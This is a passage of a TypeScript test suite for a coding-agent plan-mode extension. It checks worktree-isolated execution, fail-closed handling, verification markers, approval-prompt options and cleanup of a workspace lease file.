    assert.equal(last?.data?.flow?.execution, "worktree");
  });

  it("stops the flow when the isolated merge conflicts", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    state.onEmit = (event, data) => {
      if (event === "pi-subagent:run") {
        data.accept();
        data.respond({ id: data.id, ok: true, result: { mergeStatus: "conflict", mergeError: "patch does not apply" } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-iso-conflict-");
    const noticeList: Array<{ message: string; type?: string }> = [];
    const ctx = fakeCtx({
      hasUI: true, cwd: flowCwd,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (message: string, type?: string) => noticeList.push({ message, type }), theme: { fg: (_s: string, t: string) => t } },
    });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Iso", content: "# Iso\nWork." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);

    assert.equal(state.entries.at(-1)?.data?.flow?.phase, "stopped");
    assert.ok(noticeList.some((n) => /conflicted/.test(n.message)), "conflict is reported");
  });

  it("fails closed when pi-subagent never accepts the isolation dispatch", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    // No onEmit handler → no listener, like a pi-subagent-less install.

    const flowCwd = createGitRepo("pi-plan-iso-missing-");
    const noticeList: Array<{ message: string; type?: string }> = [];
    const ctx = fakeCtx({
      hasUI: true, cwd: flowCwd,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (message: string, type?: string) => noticeList.push({ message, type }), theme: { fg: (_s: string, t: string) => t } },
    });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Iso", content: "# Iso\nWork." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);

    assert.equal(state.entries.at(-1)?.data?.flow?.phase, "stopped");
    assert.ok(noticeList.some((n) => /pi-subagent is unavailable/.test(n.message)));
  });

  it("stops when the isolated child finishes without the verification marker", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    state.onEmit = (event, data) => {
      if (event === "pi-subagent:run") {
        data.accept();
        data.respond({
          id: data.id,
          ok: true,
          result: { mergeStatus: "applied", messages: [{ role: "assistant", content: [{ type: "text", text: "I changed things but did not verify." }] }] },
        });
      }
    };

    const flowCwd = createGitRepo("pi-plan-iso-nomarker-");
    const noticeList: Array<{ message: string }> = [];
    const ctx = fakeCtx({
      hasUI: true, cwd: flowCwd,
      ui: { setStatus: () => {}, setWidget: () => {}, notify: (message: string) => noticeList.push({ message }), theme: { fg: (_s: string, t: string) => t } },
    });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Iso", content: "# Iso\nWork." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);

    assert.equal(state.entries.at(-1)?.data?.flow?.phase, "stopped");
    assert.ok(noticeList.some((n) => /marker missing/.test(n.message)));
  });

  it("inlines the plan for the isolated child (untracked .agents/ is absent from a fresh worktree)", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    let isolationRequest: any;
    state.onEmit = (event, data) => {
      if (event === "pi-subagent:run") {
        isolationRequest = data;
        data.accept();
        data.respond({
          id: data.id,
          ok: true,
          result: { mergeStatus: "applied", messages: [{ role: "assistant", content: [{ type: "text", text: "Done. [verification: pass]" }] }] },
        });
      }
      if (event === "pi-review:run") {
        data.accept();
        data.respond({ id: data.id, ok: true, result: { summary: "clean", findings: [] } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-iso-inline-");
    const ctx = fakeCtx({ hasUI: true, cwd: flowCwd });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Inline", content: "# Inline\nDo the thing." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);

    assert.ok(isolationRequest, "implement dispatched");
    assert.match(isolationRequest.task, /<<<PLAN/, "plan content is inlined for the child");
    assert.match(isolationRequest.task, /Do the thing\./, "plan body travels with the task");
    assert.match(isolationRequest.task, /\[verification: pass\]/, "marker contract still present");
  });

  it("worktree mode ignores host settles (no double-advance)", async () => {
    writePrefs(JSON.stringify({ version: 3, flowIsolation: "worktree" }));
    const state = createFakePi(["read"], { plan: true });
    let dispatchCount = 0;
    state.onEmit = (event, data) => {
      if (event === "pi-subagent:run") {
        dispatchCount++;
        data.accept();
        data.respond({
          id: data.id,
          ok: true,
          result: { mergeStatus: "applied", messages: [{ role: "assistant", content: [{ type: "text", text: "Done. [verification: pass]" }] }] },
        });
      }
      if (event === "pi-review:run") {
        data.accept();
        data.respond({ id: data.id, ok: true, result: { summary: "clean", findings: [] } });
      }
    };

    const flowCwd = createGitRepo("pi-plan-iso-settle-");
    const ctx = fakeCtx({ hasUI: true, cwd: flowCwd });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    await state.toolDefs.write_plan.execute("c1", { title: "Iso", content: "# Iso\nWork." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("flow", ctx);
    assert.equal(dispatchCount, 1, "one implement dispatch");

    // A stray host settle must not re-enter the isolated flow.
    await state.handlers.agent_settled?.[0]({}, ctx);
    assert.equal(dispatchCount, 1, "host settle does not dispatch");
    assert.equal(state.entries.at(-1)?.data?.flow?.phase, "done", "flow state untouched by the stray settle");
  });
});

describe("pi 1.12 compatibility (blockedKind, custom before_agent_start, appendUsage)", () => {
  it("passes blockedKind: permission on plan approval prompts and blockedKind: question on ask_user_question", async () => {
    const state = createFakePi(["read", "bash"], { plan: true });
    const seenOpts: Array<{ title: string; opts: any }> = [];
    const ctx = fakeCtx({ hasUI: true, cwd: process.cwd() });
    ctx.ui.select = async (title: string, _options: string[], opts?: any) => {
      seenOpts.push({ title, opts });
      return undefined;
    };
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);

    // 1. Confirm-tier bash approval gate (planApprovalPrompt)
    await state.handlers.tool_call?.[0]({ toolName: "bash", input: { command: "unknown-tool --check" } }, ctx);
    assert.deepEqual(seenOpts[0]?.opts, { blockedKind: "permission" }, "approval select must set blockedKind: permission");

    // 2. ask_user_question interactive picker
    await state.toolDefs.ask_user_question.execute("q1", {
      question: "Which approach?",
      options: [{ label: "A" }, { label: "B" }],
    }, undefined, undefined, ctx);
    assert.deepEqual(seenOpts[1]?.opts, { blockedKind: "question" }, "question select must set blockedKind: question");

    // 3. /plan-approve picker
    await state.toolDefs.write_plan.execute("p1", { title: "Demo", content: "# Demo\nPlan." }, undefined, undefined, ctx);
    await state.commands["plan-approve"].handler("", ctx);
    assert.deepEqual(seenOpts[2]?.opts, { blockedKind: "permission" }, "plan-approve select must set blockedKind: permission");
  });

  it("before_agent_start handles custom-message events safely in plan mode", async () => {
    const state = createFakePi(["read"], { plan: true });
    const ctx = fakeCtx({ hasUI: true, cwd: process.cwd() });
    await state.handlers.session_start?.[0]({ reason: "startup" }, ctx);
    const res = await state.handlers.before_agent_start?.[0]({
      type: "before_agent_start",
      messageType: "custom",
      message: { role: "custom", customType: "trigger", content: "wake", display: false, timestamp: 0 },
      systemPrompt: "Base prompt",
    }, ctx);
    assert.match(res?.systemPrompt ?? "", /## Plan Mode/, "plan prompt still chained on custom-message turns");
  });

  it("records secondary usage via pi.appendUsage for /btw when present and skips when absent", async () => {
    const sampleUsage = { input: 30, output: 12, cacheRead: 0, cacheWrite: 0, totalTokens: 42, cost: { input: 0.001, output: 0.001, cacheRead: 0, cacheWrite: 0, total: 0.002 } };
    const makeModelCtx = () => fakeCtx({
      mode: "print",
      hasUI: false,
      model: { provider: "fake", id: "btw-model" },
      sessionManager: {
        getBranch: () => [],
        getEntries: () => [],
        getLeafId: () => null,
        getSessionId: () => "btw-session",
      },
      modelRegistry: {
        find: () => ({ provider: "fake", id: "btw-model" }),
        getApiKeyAndHeaders: async () => ({ ok: true, apiKey: "k", headers: {}, env: {} }),
        getRegisteredProviderConfig: () => ({
          streamSimple: () => ({
            async *[Symbol.asyncIterator]() { yield { type: "text_delta", delta: "Answer" }; },
            result: async () => ({ stopReason: "stop", content: [{ type: "text", text: "Answer" }], usage: sampleUsage }),
          }),
        }),
      },
    });

    const recorded: any[] = [];
    const withUsage = createFakePi(["read"]);
    withUsage.pi.appendUsage = (rec: any) => recorded.push(rec);
    await withUsage.commands.btw.handler("what happened?", makeModelCtx());
    assert.deepEqual(recorded, [{ kind: "plan", provider: "fake", model: "btw-model", usage: sampleUsage, note: "btw" }]);

    // Without pi.appendUsage (older Pi 1.0-1.7)
    const withoutUsage = createFakePi(["read"]);
    await withoutUsage.commands.btw.handler("what happened?", makeModelCtx());
  });

  it("session_shutdown removes the active workspace lease without throwing", async () => {
    const state = createFakePi(["read"]);
    const leasePath = path.join(TMP, ".pi", "agent", "pi-plan_leases", `${process.pid}.json`);
    mkdirSync(path.dirname(leasePath), { recursive: true });
    writeFileSync(leasePath, JSON.stringify({ pid: process.pid, cwd: process.cwd(), startedAt: Date.now() }));
    assert.equal(existsSync(leasePath), true);

    await state.handlers.session_shutdown?.[0]({}, fakeCtx({ hasUI: false, cwd: process.cwd() }));
    assert.equal(existsSync(leasePath), false, "session_shutdown must remove the workspace lease file");
  });
});
